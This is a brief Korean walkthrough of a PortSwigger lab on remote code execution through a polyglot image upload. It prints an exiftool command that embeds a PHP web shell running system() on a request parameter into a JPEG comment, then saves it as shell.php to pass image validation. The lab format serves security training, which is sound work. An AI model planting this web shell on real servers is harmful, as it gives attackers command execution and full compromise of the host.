# 폴리글랏 웹 셸 업로드를 통한 원격 코드 실행

- 원문: [Lab](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

폴리글랏(이미지+코드) 업로드로 RCE.

## 풀이

유효한 이미지 헤더 뒤에 PHP를 붙여 내용 검사를 통과시킨다.

```
exiftool -Comment='<?php echo system($_GET["c"]); ?>' img.jpg → shell.php
```

## 포인트

- 이미지 검증을 통과하면서 코드도 포함.
